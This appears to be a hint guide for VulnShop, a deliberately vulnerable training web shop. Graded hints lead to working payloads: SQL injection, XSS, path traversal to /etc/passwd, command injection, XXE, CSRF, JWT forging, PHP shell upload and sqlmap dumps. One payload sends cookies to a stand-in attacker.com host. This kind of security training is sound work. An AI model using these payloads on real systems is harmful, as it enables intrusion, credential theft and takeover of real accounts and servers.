# VulnShop - Penetration Testing Hints

This document provides progressive hints for discovering vulnerabilities in VulnShop. Hints are organized by difficulty level and provide increasingly specific guidance.

## 🟢 Easy Level Hints

### SQL Injection in Login

**Level 1 Hint**: The login form accepts username and password. What happens if you enter special characters?

**Level 2 Hint**: Try entering a single quote (') in the username field. Do you see an error message?

**Level 3 Hint**: SQL queries use quotes to delimit strings. Can you break out of the string context?

**Level 4 Hint**: Try these payloads:
- `admin'--`
- `' OR '1'='1'--`
- `admin' OR '1'='1'--`

### Stored XSS in Reviews

**Level 1 Hint**: You can leave reviews on products. What kind of input does the review form accept?

**Level 2 Hint**: Try entering HTML tags in your review comment. Are they rendered or escaped?

**Level 3 Hint**: Can you inject a `<script>` tag that executes JavaScript?

**Level 4 Hint**: Try: `<script>alert('XSS')</script>` or `<img src=x onerror=alert('XSS')>`

### Plaintext Passwords

**Level 1 Hint**: Create a new account and then try to view the database. How are passwords stored?

**Level 2 Hint**: Check the SQLite database file. You can use: `sqlite3 vulnshop.db "SELECT * FROM users"`

**Level 3 Hint**: Notice that passwords are stored in plaintext, not hashed.

### Weak JWT Secret

**Level 1 Hint**: After logging in, check your cookies. What authentication mechanism is used?

**Level 2 Hint**: Use jwt.io to decode your JWT token. What information does it contain?

**Level 3 Hint**: The JWT secret is weak and predictable. Check the .env file.

**Level 4 Hint**: Try forging a token with `role: 'admin'` using the weak secret.

### Reflected XSS in Search

**Level 1 Hint**: Use the product search functionality. Where does your search query appear on the page?

**Level 2 Hint**: The search term is reflected in the page without proper encoding.

**Level 3 Hint**: Try searching for: `<script>alert('XSS')</script>`

## 🟡 Medium Level Hints

### NoSQL Injection in Search

**Level 1 Hint**: The search functionality uses MongoDB. How are search queries constructed?

**Level 2 Hint**: Intercept the request with Burp Suite. What parameters are sent?

**Level 3 Hint**: MongoDB's `$where` operator can execute JavaScript. The search uses this operator.

**Level 4 Hint**: Try: `this.price > 0` or more complex JavaScript expressions.

### IDOR in User Profile

**Level 1 Hint**: View your own profile. What URL parameters are used?

**Level 2 Hint**: Try changing the `user_id` parameter to access other users' profiles.

**Level 3 Hint**: User IDs are sequential integers. Try user_id=1, 2, 3, etc.

**Level 4 Hint**: `http://localhost:3000/user/profile?user_id=1`

### IDOR in Orders

**Level 1 Hint**: Place an order and view the order details. What's in the URL?

**Level 2 Hint**: Try accessing other order IDs by changing the number in the URL.

**Level 3 Hint**: There's no authorization check - any logged-in user can view any order.

**Level 4 Hint**: `http://localhost:3000/user/order/1`

### Path Traversal in Downloads

**Level 1 Hint**: The invoice download feature accepts a filename parameter.

**Level 2 Hint**: What happens if you include `../` in the filename?

**Level 3 Hint**: Try reading system files using path traversal.

**Level 4 Hint**: `/user/download-invoice/1?file=../../../../etc/passwd`

### Unrestricted File Upload

**Level 1 Hint**: The avatar upload feature - what file types are allowed?

**Level 2 Hint**: Try uploading a PHP file or executable.

**Level 3 Hint**: There's no file type validation. Upload any file type.

**Level 4 Hint**: Upload a PHP shell and try to access it in the uploads directory.

### CSRF Vulnerabilities

**Level 1 Hint**: Forms don't have CSRF tokens. Can you trick a user into performing actions?

**Level 2 Hint**: Create an HTML page that submits a form to the vulnerable endpoint.

**Level 3 Hint**: Focus on state-changing operations like password reset, profile update, etc.

**Level 4 Hint**: 
```html
<form method="POST" action="http://localhost:3000/auth/reset-password">
  <input type="hidden" name="email" value="victim@example.com">
  <input type="hidden" name="new_password" value="hacked123">
</form>
<script>document.forms[0].submit();</script>
```

### Session Issues

**Level 1 Hint**: Examine the session cookie. What are its properties?

**Level 2 Hint**: The httpOnly flag is false - cookies can be accessed via JavaScript.

**Level 3 Hint**: Combine with XSS to steal session cookies.

**Level 4 Hint**: `<script>fetch('http://attacker.com/?cookie='+document.cookie)</script>`

## 🔴 Hard Level Hints

### Privilege Escalation via Registration

**Level 1 Hint**: Look at the registration form. What fields are accepted by the backend?

**Level 2 Hint**: Intercept the registration request. Can you add extra parameters?

**Level 3 Hint**: Try adding a `role` parameter to the registration request.

**Level 4 Hint**: 
```bash
curl -X POST http://localhost:3000/auth/register \
  -d "username=hacker&email=hacker@test.com&password=test123&role=admin"
```

### JWT Manipulation

**Level 1 Hint**: The JWT secret is weak. Can you forge tokens?

**Level 2 Hint**: Extract or guess the JWT secret (check .env or use brute force).

**Level 3 Hint**: Create a new JWT with role='admin'.

**Level 4 Hint**: Use jwt.io or a JWT library:
```javascript
const jwt = require('jsonwebtoken');
const token = jwt.sign({id: 1, username: 'hacker', role: 'admin'}, 'weak-jwt-secret');
```

### API SQL Injection

**Level 1 Hint**: The API has endpoints that query the database. Check `/api/user/:id`.

**Level 2 Hint**: The user ID is concatenated directly into SQL query.

**Level 3 Hint**: Try UNION-based SQL injection to extract data.

**Level 4 Hint**: `/api/user/1 UNION SELECT 1,username,password,role FROM users--`

### Mass Assignment in API

**Level 1 Hint**: The `/api/user/update` endpoint accepts JSON data.

**Level 2 Hint**: What fields can you update? Try adding unexpected fields.

**Level 3 Hint**: Try updating your role field to 'admin'.

**Level 4 Hint**:
```bash
curl -X POST http://localhost:3000/api/user/update \
  -H "Content-Type: application/json" \
  -d '{"id": 2, "role": "admin"}'
```

### Command Injection

**Level 1 Hint**: Admin panel has system tools. The ping function is vulnerable.

**Level 2 Hint**: The host parameter is passed directly to the ping command.

**Level 3 Hint**: Use shell metacharacters to inject additional commands.

**Level 4 Hint**: Try: `localhost; whoami` or `localhost && cat /etc/passwd`

### Path Traversal in Logs

**Level 1 Hint**: Admin can view log files. How is the file path constructed?

**Level 2 Hint**: Can you use `../` to escape the logs directory?

**Level 3 Hint**: Try reading sensitive files like `/etc/passwd` or source code.

**Level 4 Hint**: File parameter: `../../../../etc/passwd`

### XXE Attack

**Level 1 Hint**: The `/api/import-products` endpoint accepts XML.

**Level 2 Hint**: XML parsers can be configured to resolve external entities.

**Level 3 Hint**: Define an external entity that reads a local file.

**Level 4 Hint**:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<products>
  <product>
    <name>&xxe;</name>
  </product>
</products>
```

### NoSQL Injection via API

**Level 1 Hint**: The `/api/search` endpoint accepts a query parameter.

**Level 2 Hint**: This query is passed to MongoDB's `$where` operator.

**Level 3 Hint**: You can execute arbitrary JavaScript in the MongoDB context.

**Level 4 Hint**: `{"query": "this.price < 1000 || true"}` to bypass filters.

## 🔗 Vulnerability Chain Hints

### Chain: User to Admin

**Step 1**: Find a way to extract data from the database (SQL injection).

**Step 2**: Extract admin credentials or JWT secret.

**Step 3**: Either login as admin or forge an admin JWT token.

**Step 4**: Access admin panel and explore elevated privileges.

### Chain: RCE Combination

**Step 1**: Upload a malicious file (PHP shell or script).

**Step 2**: Find where the file is stored (path traversal or directory listing).

**Step 3**: Execute the uploaded file or use command injection in admin panel.

**Step 4**: Establish persistence or pivot to other systems.

## General Tips

1. **Use Burp Suite or OWASP ZAP**: Intercept and modify requests.

2. **Check Source Code**: View page source for comments, hidden fields, or client-side validation.

3. **Test Authentication**: Always test bypass techniques on login/auth endpoints.

4. **Enumerate**: Try sequential IDs, common usernames, default credentials.

5. **Chain Vulnerabilities**: Low-severity bugs can become critical when combined.

6. **Document Everything**: Keep notes of your findings for the report.

7. **Think Like an Attacker**: What's the worst thing you could do with each feature?

## Tool Commands

### Burp Suite
- Configure browser to use Burp as proxy (localhost:8080)
- Use Repeater to modify and resend requests
- Use Intruder for automated testing

### sqlmap
```bash
# Test login form
sqlmap -u "http://localhost:3000/auth/login" --data="username=test&password=test" --risk=3 --level=5

# Test API endpoint
sqlmap -u "http://localhost:3000/api/user/1" --dump
```

### curl Testing
```bash
# Test SQL injection
curl -X POST http://localhost:3000/auth/login \
  -d "username=admin'--&password=anything"

# Test API
curl http://localhost:3000/api/user/1

# Test file upload
curl -X POST http://localhost:3000/user/profile/upload-avatar \
  -F "avatar=@shell.php"
```

---

**Remember**: Take your time, be methodical, and document all findings. Real penetration testing requires patience and attention to detail!
